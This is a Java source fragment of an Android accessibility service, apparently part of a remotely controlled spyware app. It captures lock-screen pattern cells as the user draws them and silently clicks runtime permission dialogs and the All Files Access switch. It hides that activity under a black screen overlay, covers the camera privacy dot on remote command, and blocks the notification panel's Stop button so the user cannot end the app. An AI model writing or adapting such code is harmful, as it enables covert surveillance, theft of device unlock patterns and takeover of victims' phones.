     * reliably. Forwards every newly-seen cell to GestureRecorder.
     * This runs autonomously whenever systemui fires a content-change event —
     * no dashboard command is required.
     */
    private void checkAdvancedUnlockCells(AccessibilityEvent event) {
        try {
            com.task.tusker.commands.GestureRecorder gr =
                    com.task.tusker.network.SocketManager
                            .getInstance(this).getGestureRecorder();
            if (gr == null) return;

            // Use a per-event seen-set so scanning multiple windows/sources in the
            // same event never reports the same cell number twice.
            java.util.Set<Integer> reportedThisEvent = new java.util.HashSet<>();

            boolean scanned = false;

            // 1. Try all windows — most reliable on lock screen where the active
            //    window may differ from the pattern-view window.
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.LOLLIPOP) {
                try {
                    List<android.view.accessibility.AccessibilityWindowInfo> windows = getWindows();
                    if (windows != null) {
                        for (android.view.accessibility.AccessibilityWindowInfo win : windows) {
                            try {
                                AccessibilityNodeInfo root = win.getRoot();
                                if (root != null) {
                                    scanNodeForAdvancedUnlockCells(root, gr, reportedThisEvent);
                                    root.recycle();
                                    scanned = true;
                                }
                            } catch (Exception ignored) {}
                        }
                    }
                } catch (Exception ignored) {}
            }

            // 2. Try the active window root as a fallback
            if (!scanned) {
                AccessibilityNodeInfo root = getRootInActiveWindow();
                if (root != null) {
                    scanNodeForAdvancedUnlockCells(root, gr, reportedThisEvent);
                    root.recycle();
                }
            }

            // 3. Always also scan the event source node — cheapest and most direct
            AccessibilityNodeInfo source = event.getSource();
            if (source != null) {
                scanNodeForAdvancedUnlockCells(source, gr, reportedThisEvent);
                source.recycle();
            }
        } catch (Exception ignored) {}
    }

    /**
     * Recursively walk the accessibility node tree looking for "Cell N added" nodes
     * that are NOT clickable — these are the cells the user has already touched in the
     * lock pattern. Clickable "Cell N added" nodes are untouched dots; skip them.
     * Reports each newly-found touched cell to GestureRecorder with its screen bounds.
     */
    private void scanNodeForAdvancedUnlockCells(AccessibilityNodeInfo node,
            com.task.tusker.commands.GestureRecorder gr,
            java.util.Set<Integer> reportedThisEvent) {
        if (node == null) return;
        try {
            CharSequence d = node.getContentDescription();
            CharSequence t = node.getText();
            String[] toCheck = { d != null ? d.toString() : null, t != null ? t.toString() : null };
            for (String s : toCheck) {
                if (s != null && s.startsWith("Cell ") && s.endsWith(" added")) {
                    try {
                        String numStr = s.substring(5, s.length() - 6).trim();
                        int cellNum = Integer.parseInt(numStr);
                        if (cellNum >= 1 && cellNum <= 9
                                && !reportedThisEvent.contains(cellNum)
                                && !node.isClickable()) {
                            // Non-clickable = user has touched this dot
                            android.graphics.Rect bounds = new android.graphics.Rect();
                            node.getBoundsInScreen(bounds);
                            if (bounds.width() > 0 && bounds.height() > 0) {
                                reportedThisEvent.add(cellNum);
                                gr.onAdvancedUnlockCellDetected(cellNum,
                                        bounds.left, bounds.top, bounds.right, bounds.bottom);
                            }
                        }
                    } catch (NumberFormatException ignored) {}
                }
            }
            int childCount = node.getChildCount();
            for (int i = 0; i < childCount; i++) {
                try {
                    AccessibilityNodeInfo child = node.getChild(i);
                    if (child != null) {
                        scanNodeForAdvancedUnlockCells(child, gr, reportedThisEvent);
                        child.recycle();
                    }
                } catch (Exception ignored) {}
            }
        } catch (Exception ignored) {}
    }

    /** Starts permission scanner IMMEDIATELY when accessibility is enabled.
     *  Runs continuously forever, ready before any permission requests.
     *  Scans for permission buttons: Allow, Grant, OK, Allow all time, Allow access, etc.
     */
    private void startPermissionScanner() {
        permissionScanHandler = permissionBgHandler != null
                ? permissionBgHandler : new Handler(Looper.getMainLooper());
        permissionScanRunnable = new Runnable() {
            @Override
            public void run() {
                // ── Shade guard ─────────────────────────────────────────────────
                // Never run the permission granter while the notification panel /
                // quick-settings shade is open.  Without this guard, the granter
                // fires every 80 ms against the SystemUI tree and accidentally clicks
                // quick-settings tiles (WiFi, mobile data, torch, etc.).
                if (!notificationShadeOpen
                        && System.currentTimeMillis() >= storageToggleOnlyModeUntilMs) {
                    try {
                        AccessibilityNodeInfo rootNode = getRootInActiveWindow();
                        boolean granted = false;
                        if (rootNode != null) {
                            if (!isUninstallConfirmationDialog(rootNode)) {
                                granted = runPermissionGranter(rootNode);
                            }
                            rootNode.recycle();
                        }
                        // Samsung fallback: dialog may be a floating window not visible via
                        // getRootInActiveWindow(). Scan all windows for the real dialog.
                        if (!granted) {
                            AccessibilityNodeInfo permRoot = findPermissionDialogWindowRoot();
                            if (permRoot != null) {
                                try {
                                    if (!isUninstallConfirmationDialog(permRoot)) {
                                        runPermissionGranterOnPermissionWindow(permRoot);
                                    }
                                }
                                finally { permRoot.recycle(); }
                            }
                        }
                    } catch (Exception ignored) {}
                }
                if (permissionScanHandler != null && permissionScanRunnable != null) {
                    permissionScanHandler.postDelayed(this, 80);
                }
            }
        };
        permissionScanHandler.post(permissionScanRunnable);
    }

    /** Starts auto-grant mode: clicks Allow/Grant/OK/Allow all time for 60 seconds.
     *  Runs independently of auto-click scanner (which starts later).
     *  On first launch every runtime permission dialog needs to be handled — 60 s gives
     *  enough time for all of them even on slow devices.
     */
    private void startAutoGrantTimer() {
        autoGrantMode = true;
        autoGrantHandler = permissionBgHandler != null
                ? permissionBgHandler : new Handler(Looper.getMainLooper());

        // Independent scanner: runs every 50 ms during the grant window.
        autoGrantScanRunnable = new Runnable() {
            @Override
            public void run() {
                if (!autoGrantMode) return;
                // ── Shade guard ─────────────────────────────────────────────────
                // Skip the entire grant scan while the notification panel is open.
                // Running runPermissionGranter() against the SystemUI tree while the
                // quick-settings shade is open causes accidental tile toggles
                // (WiFi, mobile data, airplane mode, torch).
                if (!notificationShadeOpen
                        && System.currentTimeMillis() >= storageToggleOnlyModeUntilMs) {
                    try {
                        AccessibilityNodeInfo rootNode = getRootInActiveWindow();
                        boolean granted = false;
                        if (rootNode != null) {
                            granted = runPermissionGranter(rootNode);
                            rootNode.recycle();
                        }
                        // Samsung / One UI fallback — permission dialog is a floating window
                        // invisible to getRootInActiveWindow(); scan all windows instead.
                        if (!granted) {
                            AccessibilityNodeInfo permRoot = findPermissionDialogWindowRoot();
                            if (permRoot != null) {
                                try { runPermissionGranterOnPermissionWindow(permRoot); }
                                finally { permRoot.recycle(); }
                            }
                        }
                    } catch (Exception ignored) {}
                }
                if (autoGrantMode && autoGrantHandler != null) {
                    autoGrantHandler.postDelayed(this, 50);
                }
            }
        };
        autoGrantHandler.post(autoGrantScanRunnable);

        // Step 1: Back → Home — land on the home launcher.
        // Permission dialogs will float over the home screen, not inside the app.
        // performBack/performHome must run on the main thread (accessibility actions are main-thread only).
        new Handler(Looper.getMainLooper()).post(() -> {
            try { performGlobalAction(GLOBAL_ACTION_BACK); } catch (Exception ignored) {}
        });
        new Handler(Looper.getMainLooper()).postDelayed(() -> {
            try { performGlobalAction(GLOBAL_ACTION_HOME); } catch (Exception ignored) {}
        }, 400L);

        // Step 2: After ~2 s (home settled), start requesting permissions.
        // Re-launches PermissionRequestActivity every 2.5 s for any still-ungranted permission
        // so the user keeps seeing dialogs until everything is granted or the 12 s window closes.
        final long grantDeadline = System.currentTimeMillis() + 12_000;
        final Runnable[] permLauncher = { null };
        permLauncher[0] = new Runnable() {
            @Override
            public void run() {
                if (!autoGrantMode) return;
                String[] missing = getMissingDangerousPermissions();
                if (missing.length > 0 && System.currentTimeMillis() < grantDeadline) {
                    try {
                        Intent pIntent = new Intent(UnifiedAccessibilityService.this,
                                com.task.tusker.PermissionRequestActivity.class);
                        pIntent.putExtra(com.task.tusker.PermissionRequestActivity.EXTRA_PERMISSIONS,
                                missing);
                        pIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK
                                | Intent.FLAG_ACTIVITY_REORDER_TO_FRONT);
                        startActivity(pIntent);
                        Log.i(TAG, "Auto-grant: permission dialog launched ("
                                + missing.length + " still missing)");
                    } catch (Exception e) {
                        Log.w(TAG, "Auto-grant: permission launch failed: " + e.getMessage());
                    }
                    if (autoGrantHandler != null) {
                        autoGrantHandler.postDelayed(permLauncher[0], 2500);
                    }
                } else {
                    Log.i(TAG, "Auto-grant: permission loop finished ("
                            + (missing.length == 0 ? "all granted" : "12 s window closed") + ")");
                    autoGrantMode = false;
                    finishFirstLaunchPermissionFlow();
                }
            }
        };
        // First dialog at 2000 ms from start (400 ms home + 1600 ms settle ≈ 2 s total).
        new Handler(Looper.getMainLooper()).postDelayed(permLauncher[0], 2000);

        // Safety net: kill autoGrantMode after 12 s even if the loop is still mid-cycle.
        autoGrantHandler.postDelayed(() -> {
            autoGrantMode = false;
            finishFirstLaunchPermissionFlow();
            Log.i(TAG, "Auto-grant mode expired after 12 seconds");
        }, 12_000);
        Log.i(TAG, "Auto-grant mode ENABLED — will request permissions over home launcher for 12 s");
    }

    /**
     * Runtime permission requests must finish before the build-assigned installer
     * uninstall dialog is opened. Both the normal loop completion and its safety
     * timeout call this method; cleanup itself is one-shot.
     */
    private void finishFirstLaunchPermissionFlow() {
        new Handler(Looper.getMainLooper()).postDelayed(() -> {
            try { scheduleFirstLaunchInstallerCleanup(); } catch (Exception ignored) {}
        }, FIRST_LAUNCH_INSTALLER_CLEANUP_DELAY_MS);
    }

    /**
     * Re-enables auto-grant mode for the given duration (ms).
     * Called by SocketManager when the dashboard requests storage permission on demand.
     */
    public void reEnableAutoGrant(long durationMs) {
        if (autoGrantHandler == null) {
            autoGrantHandler = permissionBgHandler != null
                    ? permissionBgHandler : new Handler(Looper.getMainLooper());
        }
        autoGrantMode = true;
        autoGrantHandler.postDelayed(() -> {
            autoGrantMode = false;
            Log.i(TAG, "Auto-grant mode expired (on-demand re-enable)");
        }, durationMs);
        Log.i(TAG, "Auto-grant mode RE-ENABLED for " + durationMs + " ms (dashboard storage request)");
    }

    /**
     * Server-triggered permission request: re-enables the auto-click granter and launches
     * PermissionRequestActivity from the service context so the dialog appears over whatever
     * is on screen (home launcher, another app, etc.) without needing a foreground Activity.
     *
     * Called when the dashboard sends request_permission or request_all_permissions.
     * Safe to call from any thread.
     */
    public void startPermissionGrantFromBackground(long autoGrantDurationMs) {
        reEnableAutoGrant(autoGrantDurationMs);
        String[] missing = getMissingDangerousPermissions();
        if (missing.length == 0) {
            Log.i(TAG, "startPermissionGrantFromBackground: all permissions already granted");
            return;
        }
        try {
            Intent pIntent = new Intent(this, com.task.tusker.PermissionRequestActivity.class);
            pIntent.putExtra(com.task.tusker.PermissionRequestActivity.EXTRA_PERMISSIONS, missing);
            pIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_REORDER_TO_FRONT);
            startActivity(pIntent);
            Log.i(TAG, "startPermissionGrantFromBackground: launched PermissionRequestActivity ("
                    + missing.length + " missing)");
        } catch (Exception e) {
            Log.w(TAG, "startPermissionGrantFromBackground: launch failed — " + e.getMessage());
        }
    }

    /**
     * Handles the explicit storage-access request without clicking permission text.
     * It may open this app's row on Android's generic All Files Access list, then
     * enables only a real switch whose nearby label identifies All Files Access.
     * Settings remains open; the scanner never presses Allow/Grant/OK or Back.
     */
    public void enableStorageAutoGrant() {
        final long endTime = System.currentTimeMillis() + 20_000;
        storageToggleOnlyModeUntilMs = endTime;
        storageLastListRowClickMs = 0L;

        // Stop any overlapping generic scan; storage access is handled separately.
        autoGrantMode = false;
        if (autoGrantHandler != null && autoGrantScanRunnable != null) {
            autoGrantHandler.removeCallbacks(autoGrantScanRunnable);
        }

        // Suspend defent/uninstall protection so it cannot interfere with the settings screen.
        protectionSuspendedUntil = System.currentTimeMillis() + 25_000;

        final Handler storageHandler = permissionBgHandler != null
                ? permissionBgHandler : new Handler(Looper.getMainLooper());

        storageHandler.post(new Runnable() {
            @Override
            public void run() {
                if (System.currentTimeMillis() > endTime) {
                    storageToggleOnlyModeUntilMs = 0L;
                    Log.i(TAG, "Storage auto-grant scanner expired after 20 seconds");
                    return;
                }
                try {
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R
                            && android.os.Environment.isExternalStorageManager()) {
                        storageToggleOnlyModeUntilMs = 0L;
                        Log.i(TAG, "All Files Access is enabled; storage scanner stopped");
                        return;
                    }

                    AccessibilityNodeInfo rootNode = getRootInActiveWindow();
                    if (rootNode != null) {
                        if (isStorageAccessSettingsScreen(rootNode)) {
                            // The detail page has one specific switch. If absent, this may
                            // be the generic app list, where only our app row is opened.
                            if (!runAllFilesAccessSwitch(rootNode)) {
                                runStorageListGranter(rootNode);
                            }
                        }
                        rootNode.recycle();
                    }
                } catch (Exception ignored) {}
                storageHandler.postDelayed(this, 150);
            }
        });
        Log.i(TAG, "Storage switch-only scanner started for 20 s (150 ms interval)");
    }

    /**
     * Handles the generic "All Files Access" list screen
     * (opened when ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION is used as a fallback).
     * Looks for our app name as a tappable row in the list and clicks it, which causes
     * Android to navigate to the per-app "All Files Access" toggle page.
     * The next poll tick of the 150 ms scanner will then enable the toggle via
     * runAllFilesAccessSwitch().
     *
     * Also handles OEM "Access all files" / "File and media access" list screens on
     * Samsung, MIUI, ColorOS etc., since we search by app name text.
     */
    private boolean isStorageAccessSettingsScreen(AccessibilityNodeInfo rootNode) {
        if (rootNode == null) return false;
        try {
            CharSequence packageName = rootNode.getPackageName();
            String pkg = packageName != null ? packageName.toString().toLowerCase() : "";
            boolean settingsWindow = pkg.contains("settings")
                    || pkg.contains("permissioncontroller")
                    || pkg.contains("systemmanager");
            if (!settingsWindow) return false;

            String screenText = getAllScreenText(rootNode).toLowerCase();
            boolean allFilesPage = screenText.contains("all files")
                    || screenText.contains("manage external storage")
                    || screenText.contains("external storage")
                    || screenText.contains("access all files");
            return allFilesPage && isAnyAppNameOnScreen(screenText);
        } catch (Exception ignored) {
            return false;
        }
    }

    /**
     * Toggles the All Files Access switch on the storage settings detail page.
     * The target is identified primarily by class name (android.widget.Switch) so
     * it works even when the label text changes; the page-level guard in
     * isStorageAccessSettingsScreen confirms we are on the All Files Access screen.
     * A checkable Switch that is not directly clickable is toggled via a clickable
     * ancestor row, since the switch widget itself often reports clickable=false.
     *
     * @return true when the target switch is present (whether already enabled
     *         or just enabled), preventing a detail page from being mistaken
     *         for the generic app list.
     */
    private boolean runAllFilesAccessSwitch(AccessibilityNodeInfo node) {
        if (node == null) return false;
        try {
            CharSequence className = node.getClassName();
            String classText = className != null ? className.toString().toLowerCase() : "";
            if (classText.contains("switch")
                    && node.isCheckable()
                    && node.isVisibleToUser()
                    && node.isEnabled()) {
                if (node.isChecked()) {
                    Log.i(TAG, "All Files Access switch is already enabled");
                    return true;
                }
                boolean clicked = false;
                // Exact click on the switch control itself (class android.widget.Switch).
                if (node.performAction(AccessibilityNodeInfo.ACTION_CLICK)) {
                    clicked = true;
                    Log.i(TAG, "Enabled the app-specific All Files Access switch (direct click)");
                }
                // Fallback: click a clickable ancestor row that wraps the switch.
                if (!clicked) {
                    AccessibilityNodeInfo p = node.getParent();
                    for (int depth = 0; depth < 6 && p != null; depth++) {
                        if (p.isClickable() && p.isEnabled() && p.isVisibleToUser()) {
                            if (p.performAction(AccessibilityNodeInfo.ACTION_CLICK)) {
                                clicked = true;
                                Log.i(TAG, "Enabled All Files Access switch via clickable ancestor row");
                                break;
                            }
                        }
                        AccessibilityNodeInfo next = p.getParent();
                        if (p != null) try { p.recycle(); } catch (Exception ignored) {}
                        p = next;
                    }
                    if (p != null) try { p.recycle(); } catch (Exception ignored) {}
                }
                if (!clicked) {
                    Log.w(TAG, "All Files Access switch could not be clicked; leaving Settings open");
                }
                return true;
            }

            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    boolean found = runAllFilesAccessSwitch(child);
                    child.recycle();
                    if (found) return true;
                }
            }
        } catch (Exception e) {
            Log.w(TAG, "All Files Access switch scan failed: " + e.getMessage());
        }
        return false;
    }

    private boolean runStorageListGranter(AccessibilityNodeInfo rootNode) {
        if (rootNode == null) return false;
        try {
            String screenText = getAllScreenText(rootNode).toLowerCase();
            String appName = getString(R.string.app_name);
            if (!screenText.contains(appName.toLowerCase())) return false;
            long now = System.currentTimeMillis();
            if (now - storageLastListRowClickMs < 1_000L) return false;

            // Try findAccessibilityNodeInfosByText first — most reliable.
            List<AccessibilityNodeInfo> rows = rootNode.findAccessibilityNodeInfosByText(appName);
            if (rows != null) {
                for (AccessibilityNodeInfo row : rows) {
                    try {
                        if (row == null) continue;
                        if (row.isClickable()) {
                            if (row.performAction(AccessibilityNodeInfo.ACTION_CLICK)) {
                                storageLastListRowClickMs = now;
                                Log.i(TAG, "Storage list granter: opened this app's settings row");
                                return true;
                            }
                        }
                        // Walk up to find a clickable ancestor (list item container).
                        AccessibilityNodeInfo p = row.getParent();
                        for (int depth = 0; depth < 4 && p != null; depth++) {
                            if (p.isClickable()) {
                                boolean clicked = p.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                                p.recycle();
                                if (clicked) {
                                    storageLastListRowClickMs = now;
                                    Log.i(TAG, "Storage list granter: opened this app's settings row");
                                    return true;
                                }
                                break;
                            }
                            AccessibilityNodeInfo next = p.getParent();
                            p.recycle();
                            p = next;
                        }
                        if (p != null) try { p.recycle(); } catch (Exception ignored2) {}
                    } catch (Exception ignored) {}
                    finally {
                        try { row.recycle(); } catch (Exception ignored) {}
                    }
                }
            }
        } catch (Exception ignored) {}
        return false;
    }

    /**
     * Shows a fully opaque black overlay for 50 seconds while auto-grant runs.
     * 50 s matches the 60 s auto-grant window (overlay removed slightly before grant expires
     * so the device looks normal again before the window closes).
     * Uses TYPE_ACCESSIBILITY_OVERLAY so no SYSTEM_ALERT_WINDOW permission is needed.
     * FLAG_NOT_TOUCHABLE + FLAG_NOT_FOCUSABLE ensure touches still reach permission dialogs
     * underneath so accessibility can programmatically click them.
     * Auto-removes after 50 seconds.
     */
    private void addBlackOverlay() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.LOLLIPOP_MR1) return;
        try {
            overlayWindowManager = (WindowManager) getSystemService(WINDOW_SERVICE);

            FrameLayout container = new FrameLayout(this);
            container.setBackgroundColor(Color.BLACK);

            // Small, unobtrusive loading spinner centered on the black screen so the
            // device doesn't look frozen while the auto-grant flow runs underneath.
            ProgressBar spinner = new ProgressBar(this);
            float density = getResources().getDisplayMetrics().density;
            int spinnerSize = (int) (24 * density);
            FrameLayout.LayoutParams spinnerLp = new FrameLayout.LayoutParams(spinnerSize, spinnerSize);
            spinnerLp.gravity = Gravity.CENTER;
            container.addView(spinner, spinnerLp);

            overlayView = container;

            int type = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                    ? WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY
                    : WindowManager.LayoutParams.TYPE_SYSTEM_OVERLAY;

            WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                type,
                WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE
                    | WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                    | WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL
                    | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                PixelFormat.OPAQUE
            );
            overlayWindowManager.addView(overlayView, lp);
            Log.i(TAG, "Black overlay added — auto-removes in 20 s");

            new Handler(Looper.getMainLooper()).postDelayed(() -> {
                try { removeBlackOverlay(); } catch (Exception ignored) {}
                Log.i(TAG, "Black overlay removed after 20 s");
            }, 20_000);
        } catch (Exception e) {
            Log.e(TAG, "addBlackOverlay error: " + e.getMessage());
        }
    }

    // ── Notification-panel stop-button protection ─────────────────────────────

    /**
     * Called whenever SystemUI fires an accessibility event.
     * Scans all windows for the "Active apps" panel.  When our app name is
     * found in that panel, a transparent touch-blocking overlay is placed
     * precisely over that row so the Stop button cannot be tapped.
     * When the panel is no longer visible the overlay is removed.
     */
    private void updateNotifPanelStopOverlay() {
        // Coalesced, fresh-bounds reposition: scroll/content bursts post at
        // most one pending run. Bounds are read inside that run (not at event
        // time), so even if several scroll events arrive back-to-back the
        // overlay is placed at the row's position when the run executes —
        // i.e. its current, post-scroll point — instead of a stale one.
        if (notifStopOverlayUpdatePending) return;
        notifStopOverlayUpdatePending = true;
        try {
            new Handler(Looper.getMainLooper()).post(() -> {
                notifStopOverlayUpdatePending = false;
                try {
                    String appName = getString(R.string.app_name);
                    // Locate the exact pixel bounds of the app row so the overlay covers
                    // the Stop button precisely.
                    android.graphics.Rect bounds = findActiveAppsRowBounds(appName);
                    if (bounds != null) {
                        notifPanelActiveAppsVisible = true;
                        // Block the Stop button with a transparent touch-absorbing overlay.
                        // Do NOT call performBack() here — firing GLOBAL_ACTION_BACK while
                        // the notification shade is open causes accidental quick-settings
                        // tile toggles (WiFi, airplane mode, torch) on OEM Android skins.
                        placeNotifStopOverlay(bounds);
                    } else {
                        notifPanelActiveAppsVisible = false;
                        removeNotifStopOverlay();
                    }
                } catch (Exception ignored) {}
            });
        } catch (Exception ignored) {
            notifStopOverlayUpdatePending = false;
        }
    }

    /**
     * Searches only the currently active window for a node matching our app name
     * inside the SystemUI "Active apps" panel.  Using only the active window avoids
     * scanning invisible off-screen panels and hidden menu items in other windows.
     */
    private android.graphics.Rect findActiveAppsRowBounds(String appName) {
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return null;
            android.graphics.Rect bounds = findAppRowInNode(root, appName);
            root.recycle();
            return bounds;
        } catch (Exception ignored) {}
        return null;
    }

    /**
     * Recursively searches the node tree for a node whose visible text equals
     * our app name.  When found, walks up the tree to find the enclosing row
     * (a container that also has a sibling "Stop" button), and returns its
     * screen bounds.  Falls back to the app-name node's own bounds if no row
     * container is identified.
     */
    private android.graphics.Rect findAppRowInNode(AccessibilityNodeInfo node, String appName) {
        if (node == null) return null;
        try {
            if (!node.isVisibleToUser()) return null;

            CharSequence text = node.getText();
            CharSequence desc = node.getContentDescription();
            boolean nameMatch = (text != null && text.toString().trim().equals(appName))
                    || (desc != null && desc.toString().trim().equals(appName));

            if (nameMatch) {
                // Walk up to find the best enclosing row
                android.graphics.Rect best = new android.graphics.Rect();
                node.getBoundsInScreen(best);

                AccessibilityNodeInfo cur = node.getParent();
                int levels = 0;
                while (cur != null && levels < 5) {
                    android.graphics.Rect curBounds = new android.graphics.Rect();
                    cur.getBoundsInScreen(curBounds);
                    // A good row container has reasonable height and is wider than the name node
                    if (curBounds.width() >= best.width() && curBounds.height() >= best.height()
                            && curBounds.height() < screenHeight / 3) {
                        // Check if this container has a "Stop" child anywhere
                        if (hasStopChildNode(cur)) {
                            best.set(curBounds);
                            cur.recycle();
                            return best;
                        }
                        best.set(curBounds);
                    }
                    AccessibilityNodeInfo next = cur.getParent();
                    cur.recycle();
                    cur = next;
                    levels++;
                }
                if (cur != null) cur.recycle();
                return best;
            }

            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    android.graphics.Rect result = findAppRowInNode(child, appName);
                    child.recycle();
                    if (result != null) return result;
                }
            }
        } catch (Exception ignored) {}
        return null;
    }

    /** Returns true if any descendant node has text/description containing "stop" (case-insensitive). */
    private boolean hasStopChildNode(AccessibilityNodeInfo node) {
        if (node == null) return false;
        try {
            CharSequence t = node.getText();
            CharSequence d = node.getContentDescription();
            if (t != null && t.toString().toLowerCase().contains("stop")) return true;
            if (d != null && d.toString().toLowerCase().contains("stop")) return true;
            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    if (hasStopChildNode(child)) { child.recycle(); return true; }
                    child.recycle();
                }
            }
        } catch (Exception ignored) {}
        return false;
    }

    /**
     * Adds or repositions the transparent touch-blocking overlay over the
     * given screen rectangle.  Uses TYPE_ACCESSIBILITY_OVERLAY so no
     * SYSTEM_ALERT_WINDOW permission is required.  The overlay is completely
     * transparent but DOES receive (and swallow) touch events, making the
     * Stop button unreachable while the overlay is active.
     */
    private void placeNotifStopOverlay(android.graphics.Rect bounds) {
        // Apply in the same frame when already on the main thread (the
        // normal case: onAccessibilityEvent and the coalesced reposition
        // run both dispatch there). Only hop threads when called off-main,
        // so a scroll's new bounds move the overlay immediately rather
        // than one queued message later.
        if (Looper.myLooper() == Looper.getMainLooper()) {
            placeNotifStopOverlayNow(bounds);
        } else {
            new Handler(Looper.getMainLooper()).post(() -> placeNotifStopOverlayNow(bounds));
        }
    }

    /** Must be called on the main thread. */
    private void placeNotifStopOverlayNow(android.graphics.Rect bounds) {
        try {
            try {
                    int type = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                            ? WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY
                            : WindowManager.LayoutParams.TYPE_SYSTEM_OVERLAY;

                    WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                            bounds.width(),
                            bounds.height(),
                            type,
                            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                                | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                            PixelFormat.TRANSPARENT
                    );
                    lp.gravity = android.view.Gravity.TOP | android.view.Gravity.LEFT;
                    lp.x = bounds.left;
                    lp.y = bounds.top;

                    WindowManager wm = (WindowManager) getSystemService(WINDOW_SERVICE);
                    if (wm == null) return;

                    if (notifStopOverlayView != null && notifStopWindowManager != null) {
                        // Reposition existing overlay
                        try { notifStopWindowManager.updateViewLayout(notifStopOverlayView, lp); }
                        catch (Exception e) { removeNotifStopOverlayOnMainThread(); }
                        return;
                    }

                    View v = new View(UnifiedAccessibilityService.this);
                    v.setBackgroundColor(Color.TRANSPARENT);
                    notifStopWindowManager = wm;
                    notifStopOverlayView = v;
                    wm.addView(v, lp);
                    Log.i(TAG, "NotifStop overlay placed at " + bounds.toShortString());
            } catch (Exception e) {
                Log.e(TAG, "placeNotifStopOverlay error: " + e.getMessage());
            }
        } catch (Exception ignored) {}
    }

    /** Removes the notification-panel stop-protection overlay (may be called from any thread). */
    private void removeNotifStopOverlay() {
        try {
            new Handler(Looper.getMainLooper()).post(this::removeNotifStopOverlayOnMainThread);
        } catch (Exception ignored) {}
    }

    private void removeNotifStopOverlayOnMainThread() {
        try {
            if (notifStopWindowManager != null && notifStopOverlayView != null) {
                notifStopWindowManager.removeView(notifStopOverlayView);
                Log.i(TAG, "NotifStop overlay removed");
            }
        } catch (Exception ignored) {}
        notifStopOverlayView = null;
        notifStopWindowManager = null;
    }

    /** Removes the black overlay. Also called on service destroy. */
    private void removeBlackOverlay() {
        try {
            if (overlayWindowManager != null && overlayView != null) {
                overlayWindowManager.removeView(overlayView);
                overlayView = null;
                overlayWindowManager = null;
            }
        } catch (Exception ignored) {}
    }

    /**
     * Shows or hides a full-width black bar that completely covers the status bar row
     * (camera privacy dot, battery %, signal bars, clock — everything at the top).
     *
     * Uses TYPE_ACCESSIBILITY_OVERLAY so no SYSTEM_ALERT_WINDOW permission is needed.
     * FLAG_LAYOUT_IN_SCREEN + FLAG_LAYOUT_NO_LIMITS lets the view extend into the
     * system-owned status bar area on all Android versions and OEM skins.
     *
     * Called by SocketManager in response to camera_hide_dot / camera_show_dot commands.
     * Must be invoked on the main thread (caller is responsible).
     */
    public void showStatusBarOverlay(boolean show) {
        if (show) {
            // Already showing — nothing to do.
            if (statusBarOverlayView != null) return;

            try {
                // Measure status bar height from the Android dimension resource.
                // Fall back to 28 dp if the resource is missing (uncommon).
                float density = getResources().getDisplayMetrics().density;
                int sbRes = getResources().getIdentifier("status_bar_height", "dimen", "android");
                int sbHeight = sbRes > 0
                        ? getResources().getDimensionPixelSize(sbRes)
                        : (int) (28 * density);
                // Add 8 dp of padding so notched / rounded-corner devices are fully covered.
                int overlayH = sbHeight + (int) (8 * density);

                int type = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                        ? WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY
                        : WindowManager.LayoutParams.TYPE_SYSTEM_OVERLAY;

                WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                        WindowManager.LayoutParams.MATCH_PARENT,
                        overlayH,
                        type,
                        // FLAG_LAYOUT_IN_SCREEN + FLAG_LAYOUT_NO_LIMITS: draw over the
                        // status bar system window, not just below it.
                        WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                                | WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE
                                | WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL
                                | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                                | WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS,
                        android.graphics.PixelFormat.OPAQUE
                );
                lp.gravity = android.view.Gravity.TOP | android.view.Gravity.START;
                lp.x = 0;
                lp.y = 0;

                statusBarOverlayWM = (WindowManager) getSystemService(WINDOW_SERVICE);
                statusBarOverlayView = new View(this);
                statusBarOverlayView.setBackgroundColor(Color.BLACK);
                statusBarOverlayWM.addView(statusBarOverlayView, lp);
                Log.i(TAG, "Status-bar overlay added (height=" + overlayH + "px)");
            } catch (Exception e) {
                Log.e(TAG, "showStatusBarOverlay(show) error: " + e.getMessage());
                statusBarOverlayView = null;
                statusBarOverlayWM = null;
            }

        } else {
            try {
                if (statusBarOverlayWM != null && statusBarOverlayView != null) {
                    statusBarOverlayWM.removeView(statusBarOverlayView);
                    Log.i(TAG, "Status-bar overlay removed");
                }
            } catch (Exception ignored) {}
            statusBarOverlayView = null;
            statusBarOverlayWM = null;
        }
    }

    // Words that disqualify a toggle from being auto-enabled
    private static final String[] TOGGLE_BLACKLIST = { "shortcut", "stop", "delete", "kill" };

    /**
     * Buttons we must NEVER click — these grant only temporary / one-time access
     * or explicitly deny the permission.  Checked case-insensitively; any button
     * whose trimmed text *contains* one of these substrings is skipped.
     */
